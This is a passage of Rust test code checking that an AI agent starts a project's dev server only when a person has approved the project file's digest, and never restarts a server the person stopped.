        let (thread, quick) = (Uuid::new_v4(), Duration::from_millis(50));
        let given = || Given {
            found: false,
            team: json!({"A": "1"}).as_object().cloned(),
            looked_up: json!({"B": "2"}).as_object().unwrap().clone(),
        };
        s.start_lane(r, thread, id, json!({}), None).await.unwrap();
        let sent = || f.requests.lock().unwrap().last().unwrap().clone();
        for file in [json!({}), json!({"file":{"sha256":"e".repeat(64),"setup":"npm ci"}})] {
            *f.file.lock().unwrap() = file;
            assert_eq!(s.start_for_agent(r, thread, given(), quick).await.unwrap().1, "starting");
            assert_eq!(sent()["method"], "environment.start");
            assert_eq!(sent()["params"], json!({"thread":thread,"trustedSha256":null}));
            s.control(r, thread, Action::Stop).await.unwrap();
            let (yes, _) = crate::confirm::testing::fake(true);
            s.start_server(r, &crate::confirm::Confirmations::new(yes), thread, given())
                .await
                .unwrap();
            assert_eq!(sent()["params"], json!({"thread":thread,"trustedSha256":null}));
            s.control(r, thread, Action::Stop).await.unwrap();
            s.environments.lanes.lock().unwrap().get_mut(&thread).unwrap().stopped_by_person = false;
        }
        *f.file.lock().unwrap() = json!({"file":{"sha256":"e".repeat(64),"devCommand":"npm run dev"}});
        let refused = s.start_for_agent(r, thread, given(), quick).await.unwrap_err();
        assert_eq!(refused.reason, "browserServerNotApproved");
    }

    #[tokio::test]
    async fn an_agent_starts_only_the_dev_command_the_person_approved() {
        let f = Fixture::new(true).await;
        let (s, r, id) = (&f.session, &f.registry, f.project.id);
        let (thread, digest) = (Uuid::new_v4(), "e".repeat(64));
        let quick = Duration::from_millis(50);
        assert_eq!(
            s.start_for_agent(r, thread, Given::default(), quick).await.unwrap_err().reason,
            "browserNoServer",
            "a lane without an environment"
        );
        s.start_lane(r, thread, id, json!({}), None).await.unwrap();
        // No project file, or one without a dev command.
        for file in [json!({}), json!({"file":{"sha256":digest,"setup":"npm ci"}})] {
            *f.file.lock().unwrap() = file;
            assert_eq!(
                s.start_for_agent(r, thread, Given::default(), quick).await.unwrap_err().reason,
                "browserNoServer"
            );
        }
        // A file nobody approved, then one that changed after the approval: the person is needed, and nothing starts.
        *f.file.lock().unwrap() = json!({"file":{"sha256":digest,"devCommand":"npm run dev"}});
        let untrusted = s.start_for_agent(r, thread, Given::default(), quick).await.unwrap_err();
        assert_eq!(untrusted.reason, "browserServerNotApproved");
        assert!(
            untrusted.message.contains("Ask them to press Start server"),
            "{}",
            untrusted.message
        );
        assert!(untrusted.message.chars().count() <= 300);
        r.approve_file(id, &"d".repeat(64)).unwrap();
        assert_eq!(
            s.start_for_agent(r, thread, Given::default(), quick).await.unwrap_err().reason,
            "browserServerNotApproved"
        );
        assert!(f.requests.lock().unwrap().iter().all(|sent| sent["method"] != "environment.start"));
        // Approved as it is: it starts with that digest, and "starting" is answered when patience runs out first.
        r.approve_file(id, &digest).unwrap();
        let port = s.environments.port(thread).unwrap();
        assert_eq!(
            s.start_for_agent(r, thread, Given::default(), quick).await.unwrap(),
            (port, "starting", vec![])
        );
        let sent = f.requests.lock().unwrap().last().unwrap().clone();
        assert_eq!(sent["method"], "environment.start");
        assert_eq!(sent["params"], json!({"thread":thread,"trustedSha256":digest}));
        // Asked again while it starts, it only waits; it answers once the server does.
        let (answer, ()) = tokio::join!(s.start_for_agent(r, thread, Given::default(), Duration::from_secs(5)), async {
            tokio::time::sleep(Duration::from_millis(100)).await;
            s.environments.notification(json!({"thread":thread,"state":"running"}));
        });
        assert_eq!(answer.unwrap(), (port, "running", vec![]));
        assert_eq!(f.requests.lock().unwrap().last().unwrap()["method"], "environment.start");
        // One that fails says what it wrote.
        s.environments
            .notification(json!({"thread":thread,"state":"failed","lines":["error: no such module"]}));
        assert_eq!(s.environments.output(thread), ["error: no such module"]);
        let (answer, ()) = tokio::join!(s.start_for_agent(r, thread, Given::default(), Duration::from_secs(5)), async {
            tokio::time::sleep(Duration::from_millis(300)).await;
            let lines: Vec<String> = (0..30).map(|n| format!("line {n}")).collect();
            s.environments.notification(json!({"thread":thread,"state":"failed","lines":lines}));
        });
        let (_, word, output) = answer.unwrap();
        assert_eq!(
            (word, output.len(), output.last().unwrap().as_str()),
            ("stopped", OUTPUT_LINES, "line 29")
        );
    }

    /// The person's Stop holds for the agent until the person starts the server again; a server that stopped by itself
    /// is still the agent's to start.
    #[tokio::test]
    async fn an_agent_never_restarts_a_server_the_person_stopped() {
        let f = Fixture::new(true).await;
        let (s, r, id) = (&f.session, &f.registry, f.project.id);
        let (thread, digest) = (Uuid::new_v4(), "e".repeat(64));
        let quick = Duration::from_millis(50);
        *f.file.lock().unwrap() = json!({"file":{"sha256":digest,"devCommand":"npm run dev"}});
        r.approve_file(id, &digest).unwrap();
        s.start_lane(r, thread, id, json!({}), None).await.unwrap();
        let starts = || {
            f.requests
                .lock()
                .unwrap()
                .iter()
                .filter(|sent| sent["method"] == "environment.start")
                .count()
        };
        let running = || s.environments.notification(json!({"thread":thread,"state":"running"}));
        // Stopped while the agent waits for it: the agent hears who stopped it, not a failure to fix.
        let (answer, ()) = tokio::join!(s.start_for_agent(r, thread, Given::default(), Duration::from_secs(5)), async {
            tokio::time::sleep(Duration::from_millis(100)).await;
            s.control(r, thread, Action::Stop).await.unwrap();
        });
        let refusal = answer.unwrap_err();
        assert_eq!((refusal.reason.as_str(), starts()), ("browserServerStopped", 1));
        assert!(refusal.message.contains("The person stopped"), "{}", refusal.message);
        assert!(
            !refusal.message.contains("again") && !refusal.message.contains("start_server"),
            "{}",
            refusal.message
        );
        assert!(refusal.message.chars().count() <= 300);
        // Asked again, still no.
        let again = s.start_for_agent(r, thread, Given::default(), quick).await.unwrap_err();
        assert_eq!((again.reason.as_str(), starts()), ("browserServerStopped", 1));
        // The person starts it again: from then on it's the agent's to use, and to start when it fails by itself.
        s.control(r, thread, Action::Start(Given::default())).await.unwrap();
        assert!(running().is_some());
        assert_eq!(s.start_for_agent(r, thread, Given::default(), quick).await.unwrap().1, "running");
        s.environments
            .notification(json!({"thread":thread,"state":"failed","lines":["error"]}));
        assert_eq!(s.start_for_agent(r, thread, Given::default(), quick).await.unwrap().1, "starting");
        assert_eq!(starts(), 3);
    }

    #[tokio::test]
    async fn a_failed_launch_can_be_retried_and_a_failed_archive_retains_its_block() {
        let f = Fixture::new(true).await;
        let (s, r, id) = (&f.session, &f.registry, f.project.id);
        let thread = Uuid::new_v4();
        let env = &s.environments;
        r.approve_file(id, &"a".repeat(64)).unwrap();
        s.start_lane(r, thread, id, json!({}), None).await.unwrap();

        // Simulate another process taking this lane's port while it was asleep.
        let busy = TcpListener::bind((Ipv4Addr::LOCALHOST, 0)).unwrap();
        let port = env.lanes.lock().unwrap()[&thread].port;
        env.lanes.lock().unwrap().get_mut(&thread).unwrap().port = busy.local_addr().unwrap().port();
        assert_eq!(
            s.control(r, thread, Action::Start(Given::default())).await.unwrap_err().reason,
            "portBusy"
        );
        drop(busy);
        env.lanes.lock().unwrap().get_mut(&thread).unwrap().port = port;

        *f.next_error.lock().unwrap() = Some(Failure::new("engineTimeout", "Timed out."));
        assert_eq!(
            s.control(r, thread, Action::Start(Given::default())).await.unwrap_err().reason,
            "engineTimeout"
        );
        assert_eq!(f.requests.lock().unwrap().last().unwrap()["method"], "environment.stop");
        *f.next_error.lock().unwrap() = Some(changed());
        assert_eq!(
            s.control(r, thread, Action::Start(Given::default())).await.unwrap_err().reason,
            "projectFileChanged"
        );
        let event = json!({"thread":thread,"state":"running"});
        assert!(env.notification(event.clone()).is_none());
        s.control(r, thread, Action::Start(Given::default())).await.unwrap();
        assert!(env.notification(event.clone()).is_some());
        *f.next_error.lock().unwrap() = Some(Failure::new("engineTimeout", "Timed out."));
        assert!(s.control(r, thread, Action::Archive).await.is_err());
        assert_eq!(env.lanes.lock().unwrap()[&thread].port, port);
        assert!(env.notification(event).is_none());
        s.control(r, thread, Action::Archive).await.unwrap();
        assert!(env.lanes.lock().unwrap().is_empty());
    }

    #[tokio::test]
    async fn a_lane_goes_with_the_trusted_teardown_only_where_the_engine_runs_one() {
        for (words, sent) in [
            (json!(["environmentsV1", "restoreV1", "teardownV1"]), true),
            (json!(["environmentsV1", "restoreV1"]), false),
        ] {
            let f = Fixture::with_hello(json!({ "capabilities": words })).await;
            let (s, r, id) = (&f.session, &f.registry, f.project.id);
            let (before, after) = (Uuid::new_v4(), Uuid::new_v4());
            for thread in [before, after] {
                s.start_lane(r, thread, id, json!({}), None).await.unwrap();
            }
            // Nothing the person didn't trust is ever sent.
            assert_eq!(s.remove_lane(r, &f.project.root, before).await.unwrap(), None);
            assert_eq!(f.requests.lock().unwrap().last().unwrap()["params"], json!({ "thread": before }));
            r.approve_file(id, &"a".repeat(64)).unwrap();
            s.remove_lane(r, &f.project.root, after).await.unwrap();
            let last = f.requests.lock().unwrap().last().unwrap().clone();
            assert_eq!(last["method"], "thread.archive");
            let mut params = json!({ "thread": after });
            if sent {
                params["teardownSha256"] = json!("a".repeat(64));
            }
            assert_eq!(last["params"], params);
            assert!(s.environments.lanes.lock().unwrap().is_empty());
        }
    }

    #[tokio::test]
    async fn older_sidecars_never_receive_approved_commands() {
        let f = Fixture::new(false).await;
        let (s, r, p) = (&f.session, &f.registry, &f.project);
        let id = Uuid::new_v4();
        assert_eq!(s.inspect(r, p).await.unwrap()["trusted"], false);
        assert!(s.start_lane(r, id, p.id, json!({}), Some("a".repeat(64))).await.is_err());
        assert_eq!(s.start_lane(r, id, p.id, json!({}), None).await.unwrap(), json!({}));
    }
}
